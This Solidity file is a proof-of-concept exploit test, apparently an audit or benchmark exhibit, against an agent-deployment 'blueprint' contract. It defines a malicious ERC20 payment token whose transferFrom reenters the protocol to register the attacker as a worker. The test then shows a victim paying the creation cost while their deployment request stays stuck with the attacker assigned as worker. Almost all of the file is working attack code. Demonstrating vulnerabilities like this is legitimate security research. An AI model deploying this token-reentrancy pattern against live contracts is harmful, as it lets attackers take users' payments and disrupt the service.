// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintWorker_467_L06_r1 {
    function setWorkerPublicKey(bytes calldata publicKey) external;
}

interface IBlueprintStatus_467_L06_r1 {
    function requestDeploymentStatus(bytes32 requestID) external view returns (uint8, address);
}

contract MaliciousPaymentToken_467_L06_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    IBlueprintWorker_467_L06_r1 public blueprint;
    bool public reentered;
    bytes public constant FAKE_KEY = hex"deadbeef";

    constructor(address _blueprint) {
        blueprint = IBlueprintWorker_467_L06_r1(_blueprint);
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;

        // Reenter the blueprint during payment to register attacker as a worker.
        if (!reentered) {
            reentered = true;
            blueprint.setWorkerPublicKey(FAKE_KEY);
        }
        return true;
    }
}

contract Exploit_467_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        // Attacker-controlled ERC20 payment token
        MaliciousPaymentToken_467_L06_r1 token = new MaliciousPaymentToken_467_L06_r1(address(blueprint));
        address attackerWorker = address(token);

        // Admin adds the token as a valid payment address and sets create cost
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        // Victim setup: holds tokens and approves the protocol for payment
        address victim = address(0xBEEF);
        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);

        // Register watchers BEFORE any funds move
        _victim(victim);
        _attacker(attackerWorker);
        _protocol(address(blueprint));
        _measureToken(address(token));

        // Attacker registers as a worker (unrestricted setWorkerPublicKey)
        vm.prank(attackerWorker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // Victim creates an agent using the attacker worker and attacker token
        bytes32 pid = bytes32(uint256(0x1234));
        string memory base64Proposal = "base64proposal";
        string memory serverURL = "app.crestal.network";

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, base64Proposal, attackerWorker, serverURL, address(token)
        );

        // Victim paid the create cost; attacker never deploys
        assertEq(token.balanceOf(victim), 900e18, "victim should have paid the create cost");
        assertTrue(token.reentered(), "reentrancy callback did not execute");

        // Deployment request is stuck at Pickup with the attacker as designated worker
        (uint8 status, address worker) = IBlueprintStatus_467_L06_r1(address(blueprint)).requestDeploymentStatus(requestID);
        assertEq(status, 2, "request should be Pickup");
        assertEq(worker, attackerWorker, "worker should be attacker");

        // Attacker is present in the public worker list users select from
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found = false;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attackerWorker) found = true;
        }
        assertTrue(found, "attacker not registered as worker");
    }
}
